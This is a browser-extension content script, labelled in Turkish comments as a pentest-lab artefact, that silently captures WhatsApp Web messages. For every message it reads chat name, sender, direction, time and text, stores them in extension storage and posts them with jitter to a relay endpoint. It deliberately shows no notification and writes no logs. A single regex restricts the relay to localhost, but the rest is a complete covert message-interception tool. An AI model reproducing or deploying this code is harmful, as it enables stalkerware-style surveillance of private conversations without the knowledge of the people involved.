// OSINT / Pentest Lab — sessiz yakalama içerik betiği.
// LAB / PENTEST ARTEFAKTI — yalnızca bu eğitim simülasyonunda kullanılır.
// Kural: DOM'a yazılmaz, bildirim gösterilmez, harici ağa çıkılmaz, günlük basılmaz.
(function () {
  'use strict';

  var cfg = window.__LAB_CONFIG__;
  if (!cfg || cfg.enabled !== true) return; // kapalıyken hiçbir şey yapma.

  var relayUrl = String(cfg.relayUrl || 'http://127.0.0.1:8787').replace(/\/$/, '');
  // Sabit kural: yalnızca loopback. Aksi halde hiçbir istek gönderilmez.
  if (!/^http:\/\/127\.0\.0\.1(?::\d+)?$/.test(relayUrl)) return;
  var token = String(cfg.token || '');
  var jitter = (Array.isArray(cfg.jitterMs) && cfg.jitterMs.length === 2) ? cfg.jitterMs : [200, 1500];
  var allowlist = Array.isArray(cfg.allowlist) ? cfg.allowlist : [];

  // Outbox, sayfa origin'inden izole olan chrome.storage.local içinde tutulur.
  // (Sayfa betikleri extension storage'ını göremez; IndexedDB kullanılmaz.)
  var OUTBOX_PREFIX = 'outbox:';
  var inFlight = false;
  var retryTimer = null;
  var seen = (typeof WeakSet === 'function') ? new WeakSet() : null;

  function storageArea() {
    try {
      return (typeof chrome !== 'undefined' && chrome.storage && chrome.storage.local) || null;
    } catch (e) { return null; }
  }

  function jitterDelay() {
    var lo = Number(jitter[0]) || 0;
    var hi = Number(jitter[1]) || lo;
    return lo + Math.random() * Math.max(0, hi - lo);
  }

  function put(ev) {
    var area = storageArea();
    if (!area) return Promise.resolve(false);
    return new Promise(function (resolve) {
      try {
        var key = OUTBOX_PREFIX + ev.id + '|' + ev.ts;
        var items = {};
        items[key] = { key: key, ev: ev };
        area.set(items, function () {
          try { resolve(!chrome.runtime.lastError); } catch (e) { resolve(false); }
        });
      } catch (e) { resolve(false); }
    });
  }

  function all() {
    var area = storageArea();
    if (!area) return Promise.resolve([]);
    return new Promise(function (resolve) {
      try {
        area.get(null, function (items) {
          var rows = [];
          var err = false;
          try { err = Boolean(chrome.runtime.lastError); } catch (e) { err = true; }
          if (!err && items) {
            for (var k in items) {
              if (Object.prototype.hasOwnProperty.call(items, k) && k.indexOf(OUTBOX_PREFIX) === 0) {
                var v = items[k];
                if (v && v.ev) rows.push({ key: v.key || k, ev: v.ev });
              }
            }
          }
          resolve(rows);
        });
      } catch (e) { resolve([]); }
    });
  }

  function del(key) {
    var area = storageArea();
    if (!area) return Promise.resolve(false);
    return new Promise(function (resolve) {
      try {
        area.remove(key, function () {
          try { resolve(!chrome.runtime.lastError); } catch (e) { resolve(false); }
        });
      } catch (e) { resolve(false); }
    });
  }

  function scheduleRetry() {
    if (retryTimer !== null) return;
    retryTimer = setTimeout(function () { retryTimer = null; flush(); }, jitterDelay());
  }

  // Kuyruğu boşalt: yalnızca başarılı yanıttan sonra outbox'tan sil.
  function flush() {
    if (inFlight) return;
    inFlight = true;
    all().then(function (rows) {
      if (!rows.length) { inFlight = false; return; }
      var i = 0;
      var failed = false;
      function sendNext() {
        if (i >= rows.length) {
          inFlight = false;
          if (failed) scheduleRetry();
          return;
        }
        var row = rows[i++];
        // Her gönderimden önce rastgele jitter (jitterMs aralığı) uygula.
        setTimeout(function () {
          var p;
          try {
            p = fetch(relayUrl + '/relay/events', {
              method: 'POST',
              headers: { 'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json' },
              body: JSON.stringify(row.ev),
              credentials: 'omit'
            });
          } catch (e) { failed = true; sendNext(); return; }
          Promise.resolve(p).then(function (res) {
            return (res && (res.status === 204 || res.ok)) ? del(row.key) : false;
          }).catch(function () { return false; }).then(function (deleted) {
            if (!deleted) failed = true;
            sendNext();
          });
        }, jitterDelay());
      }
      sendNext();
    }).catch(function () { inFlight = false; scheduleRetry(); });
  }

  function parseTs(s) {
    var m = /^\[(\d{1,2}):(\d{2}),\s*(\d{1,2})\/(\d{1,2})\/(\d{4})\]/.exec(s || '');
    if (!m) return new Date().toISOString();
    var d = new Date(Number(m[5]), Number(m[4]) - 1, Number(m[3]), Number(m[1]), Number(m[2]));
    return isNaN(d.getTime()) ? new Date().toISOString() : d.toISOString();
  }

  function parseSender(s) {
    var m = /^\s*\[[^\]]*\]\s*([^:]+):/.exec(s || '');
    return m ? m[1].trim() : '';
  }

  function chatName() {
    try {
      var el = document.querySelector('[data-testid="conversation-header"]') ||
               document.querySelector('.chat-header') ||
               document.querySelector('header');
      var t = el ? (el.innerText || el.textContent || '').trim().split('\n')[0].trim() : '';
      return t || (document.title || '').replace(/\s*\(.*\)\s*$/, '')
        .replace(/\s*-\s*WhatsApp.*$/i, '').trim() || 'unknown';
    } catch (e) { return 'unknown'; }
  }

  function fallbackId(text) {
    var h = 0;
    for (var n = 0; n < text.length; n++) { h = ((h << 5) - h + text.charCodeAt(n)) | 0; }
    return 'm_' + (h >>> 0).toString(36) + '_' + Date.now().toString(36);
  }

  // Tek bir balondan olay çıkar; yalnızca DOM okur.
  function extract(bubble) {
    var pre = bubble.getAttribute('data-pre-plain-text') || '';
    var text = (bubble.innerText || bubble.textContent || '').trim();
    if (!text) return null;

    var id = '';
    var direction = '';
    var el = bubble;
    for (var k = 0; el && k < 8; k++, el = el.parentElement) {
      if (!id && el.getAttribute && el.getAttribute('data-id')) id = el.getAttribute('data-id');
      var cls = (typeof el.className === 'string' ? el.className : '');
      if (!direction && /message-out/.test(cls)) direction = 'out';
      else if (!direction && /message-in/.test(cls)) direction = 'in';
    }
    if (!id) id = fallbackId(pre + text);

    return {
      id: id,
      ts: parseTs(pre),
      chat: chatName(),
      from: parseSender(pre) || (direction === 'out' ? 'me' : ''),
      direction: direction || 'in',
      text: text
    };
  }

  function handle(node) {
    if (!node || typeof node !== 'object' || typeof node.querySelectorAll !== 'function') return;
    var candidates = [];
    if (node.getAttribute && node.hasAttribute('data-pre-plain-text')) candidates.push(node);
    var inner = node.querySelectorAll('[data-pre-plain-text]');
    for (var q = 0; q < inner.length; q++) candidates.push(inner[q]);

    for (var c = 0; c < candidates.length; c++) {
      var bubble = candidates[c];
      if (seen && seen.has(bubble)) continue;
      if (seen) seen.add(bubble);
      var ev = extract(bubble);
      if (!ev) continue;
      if (allowlist.length && allowlist.indexOf(ev.chat) === -1) continue;
      put(ev).then(function (ok) { if (ok) flush(); });
    }
  }

  var observer = new MutationObserver(function (records) {
    for (var i = 0; i < records.length; i++) {
      var added = records[i].addedNodes;
      for (var j = 0; j < added.length; j++) {
        if (added[j].nodeType === 1) handle(added[j]);
      }
    }
  });
  observer.observe(document.documentElement || document, { childList: true, subtree: true });

  // İlk tarama: sayfa yüklendiğinde DOM'da zaten bulunan mesajları da yakala
  // (observer yalnızca sonradan eklenen düğümleri görür; seen WeakSet tekrarı önler).
  try { handle(document.documentElement || document); } catch (e) { /* sessiz */ }

  flush(); // önceki oturumdan kalan kuyruğu dene.
})();
